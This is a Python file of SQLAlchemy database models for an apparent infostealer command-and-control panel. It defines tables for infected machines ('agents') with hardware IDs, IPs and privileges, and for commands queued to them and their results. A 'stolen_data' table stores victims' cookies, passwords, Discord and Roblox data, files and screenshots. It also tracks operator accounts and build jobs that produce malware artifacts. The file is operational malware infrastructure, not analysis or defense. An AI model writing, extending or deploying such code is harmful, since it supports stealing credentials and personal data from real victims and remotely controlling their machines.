from __future__ import annotations

import uuid
from datetime import datetime
from enum import StrEnum

from sqlalchemy import (
    BigInteger,
    Boolean,
    DateTime,
    Enum as SAEnum,
    ForeignKey,
    Index,
    Integer,
    String,
    Text,
    func,
    text,
)
from sqlalchemy.dialects.postgresql import JSONB, UUID as PGUUID
from sqlalchemy.orm import Mapped, mapped_column, relationship

from app.db.base import Base


class AgentStatus(StrEnum):
    ONLINE = "online"
    OFFLINE = "offline"
    DEAD = "dead"


class TaskStatus(StrEnum):
    PENDING = "pending"
    SENT = "sent"
    RUNNING = "running"
    DONE = "done"
    ERROR = "error"
    CANCELLED = "cancelled"


class StolenType(StrEnum):
    COOKIES = "cookies"
    PASSWORDS = "passwords"
    DISCORD = "discord"
    ROBLOX = "roblox"
    FILES = "files"
    SCREENSHOTS = "screenshots"
    SYSTEM = "system"


class PanelRole(StrEnum):
    ADMIN = "admin"
    OPERATOR = "operator"
    VIEWER = "viewer"


class BuildStatus(StrEnum):
    QUEUED = "queued"
    RUNNING = "running"
    SUCCESS = "success"
    FAILED = "failed"


def _enum(py: type[StrEnum], name: str) -> SAEnum:
    return SAEnum(py, name=name, native_enum=True, values_callable=lambda e: [m.value for m in e])


class Agent(Base):
    __tablename__ = "agents"

    id: Mapped[uuid.UUID] = mapped_column(
        PGUUID(as_uuid=True), primary_key=True, server_default=text("gen_random_uuid()")
    )
    hwid: Mapped[str] = mapped_column(String(128), unique=True, nullable=False)
    token_hash: Mapped[str] = mapped_column(String(64), unique=True, nullable=False)

    hostname: Mapped[str] = mapped_column(String(255), nullable=False, default="")
    username: Mapped[str] = mapped_column(String(128), nullable=False, default="")
    os: Mapped[str] = mapped_column(String(128), nullable=False, default="")
    os_version: Mapped[str] = mapped_column(String(255), nullable=False, default="")
    arch: Mapped[str] = mapped_column(String(32), nullable=False, default="")
    ip: Mapped[str] = mapped_column(String(64), nullable=False, default="")
    country: Mapped[str] = mapped_column(String(64), nullable=False, default="")
    privileges: Mapped[str] = mapped_column(String(32), nullable=False, default="user")

    status: Mapped[AgentStatus] = mapped_column(
        _enum(AgentStatus, "agent_status"), default=AgentStatus.OFFLINE, nullable=False
    )
    last_seen: Mapped[datetime] = mapped_column(
        DateTime(timezone=True), server_default=func.now(), nullable=False
    )
    connected_at: Mapped[datetime | None] = mapped_column(DateTime(timezone=True))
    agent_version: Mapped[str] = mapped_column(String(32), nullable=False, default="")
    tags: Mapped[list[str]] = mapped_column(JSONB, nullable=False, server_default=text("'[]'::jsonb"))
    note: Mapped[str] = mapped_column(Text, nullable=False, default="")
    pinned: Mapped[bool] = mapped_column(Boolean, nullable=False, default=False)
    created_at: Mapped[datetime] = mapped_column(
        DateTime(timezone=True), server_default=func.now(), nullable=False
    )

    tasks: Mapped[list[Task]] = relationship(
        back_populates="agent", cascade="all, delete-orphan", passive_deletes=True
    )
    stolen: Mapped[list[StolenData]] = relationship(
        back_populates="agent", cascade="all, delete-orphan", passive_deletes=True
    )

    __table_args__ = (
        Index("ix_agents_status_last_seen", "status", "last_seen"),
        Index("ix_agents_ip", "ip"),
    )


class Task(Base):
    __tablename__ = "tasks"

    id: Mapped[uuid.UUID] = mapped_column(
        PGUUID(as_uuid=True), primary_key=True, server_default=text("gen_random_uuid()")
    )
    seq: Mapped[int] = mapped_column(
        BigInteger, server_default=text("nextval('task_seq')"), nullable=False, index=True
    )
    agent_id: Mapped[uuid.UUID] = mapped_column(
        PGUUID(as_uuid=True), ForeignKey("agents.id", ondelete="CASCADE"), nullable=False, index=True
    )
    command: Mapped[dict] = mapped_column(JSONB, nullable=False)
    status: Mapped[TaskStatus] = mapped_column(
        _enum(TaskStatus, "task_status"),
        default=TaskStatus.PENDING,
        nullable=False,
        index=True,
    )
    result: Mapped[dict | None] = mapped_column(JSONB)
    error: Mapped[str | None] = mapped_column(Text)
    exit_code: Mapped[int | None] = mapped_column(Integer)
    duration_ms: Mapped[int | None] = mapped_column(Integer)

    created_by: Mapped[uuid.UUID | None] = mapped_column(
        PGUUID(as_uuid=True), ForeignKey("panel_users.id", ondelete="SET NULL")
    )
    created_at: Mapped[datetime] = mapped_column(
        DateTime(timezone=True), server_default=func.now(), nullable=False
    )
    sent_at: Mapped[datetime | None] = mapped_column(DateTime(timezone=True))
    finished_at: Mapped[datetime | None] = mapped_column(DateTime(timezone=True))

    agent: Mapped[Agent] = relationship(back_populates="tasks")

    __table_args__ = (
        Index("ix_tasks_agent_status_seq", "agent_id", "status", "seq"),
        Index("ix_tasks_created_at", "created_at"),
    )


class StolenData(Base):
    __tablename__ = "stolen_data"

    id: Mapped[uuid.UUID] = mapped_column(
        PGUUID(as_uuid=True), primary_key=True, server_default=text("gen_random_uuid()")
    )
    agent_id: Mapped[uuid.UUID] = mapped_column(
        PGUUID(as_uuid=True), ForeignKey("agents.id", ondelete="CASCADE"), nullable=False, index=True
    )
    type: Mapped[StolenType] = mapped_column(_enum(StolenType, "stolen_type"), nullable=False, index=True)
    data: Mapped[dict] = mapped_column(JSONB, nullable=False)
    domain: Mapped[str | None] = mapped_column(String(255), index=True)
    created_at: Mapped[datetime] = mapped_column(
        DateTime(timezone=True), server_default=func.now(), nullable=False
    )

    agent: Mapped[Agent] = relationship(back_populates="stolen")

    __table_args__ = (
        Index("ix_stolen_agent_type_created", "agent_id", "type", "created_at"),
        Index("ix_stolen_data_gin", "data", postgresql_using="gin"),
    )


class StoredFile(Base):
    __tablename__ = "stored_files"

    id: Mapped[uuid.UUID] = mapped_column(
        PGUUID(as_uuid=True), primary_key=True, server_default=text("gen_random_uuid()")
    )
    agent_id: Mapped[uuid.UUID] = mapped_column(
        PGUUID(as_uuid=True), ForeignKey("agents.id", ondelete="CASCADE"), nullable=False, index=True
    )
    upload_id: Mapped[str] = mapped_column(String(64), unique=True, nullable=False)
    remote_path: Mapped[str] = mapped_column(Text, nullable=False)
    local_path: Mapped[str] = mapped_column(Text, nullable=False)
    size: Mapped[int] = mapped_column(BigInteger, nullable=False, default=0)
    sha256: Mapped[str] = mapped_column(String(64), nullable=False, default="")
    direction: Mapped[str] = mapped_column(String(8), nullable=False, default="down")
    complete: Mapped[bool] = mapped_column(Boolean, nullable=False, default=False)
    created_at: Mapped[datetime] = mapped_column(
        DateTime(timezone=True), server_default=func.now(), nullable=False
    )


class PanelUser(Base):
    __tablename__ = "panel_users"

    id: Mapped[uuid.UUID] = mapped_column(
        PGUUID(as_uuid=True), primary_key=True, server_default=text("gen_random_uuid()")
    )
    username: Mapped[str] = mapped_column(String(64), unique=True, nullable=False)
    password_hash: Mapped[str] = mapped_column(String(255), nullable=False)
    role: Mapped[PanelRole] = mapped_column(
        _enum(PanelRole, "panel_role"), default=PanelRole.ADMIN, nullable=False
    )
    is_active: Mapped[bool] = mapped_column(Boolean, nullable=False, default=True)
    created_at: Mapped[datetime] = mapped_column(
        DateTime(timezone=True), server_default=func.now(), nullable=False
    )


class BuildJob(Base):
    __tablename__ = "build_jobs"

    id: Mapped[uuid.UUID] = mapped_column(
        PGUUID(as_uuid=True), primary_key=True, server_default=text("gen_random_uuid()")
    )
    config: Mapped[dict] = mapped_column(JSONB, nullable=False)
    status: Mapped[BuildStatus] = mapped_column(
        _enum(BuildStatus, "build_status"), default=BuildStatus.QUEUED, nullable=False
    )
    progress: Mapped[int] = mapped_column(Integer, nullable=False, default=0)
    log: Mapped[str] = mapped_column(Text, nullable=False, default="")
    artifact_path: Mapped[str | None] = mapped_column(Text)
    artifact_name: Mapped[str | None] = mapped_column(String(255))
    size: Mapped[int | None] = mapped_column(BigInteger)
    created_by: Mapped[uuid.UUID | None] = mapped_column(
        PGUUID(as_uuid=True), ForeignKey("panel_users.id", ondelete="SET NULL")
    )
    created_at: Mapped[datetime] = mapped_column(
        DateTime(timezone=True), server_default=func.now(), nullable=False
    )
    finished_at: Mapped[datetime | None] = mapped_column(DateTime(timezone=True))
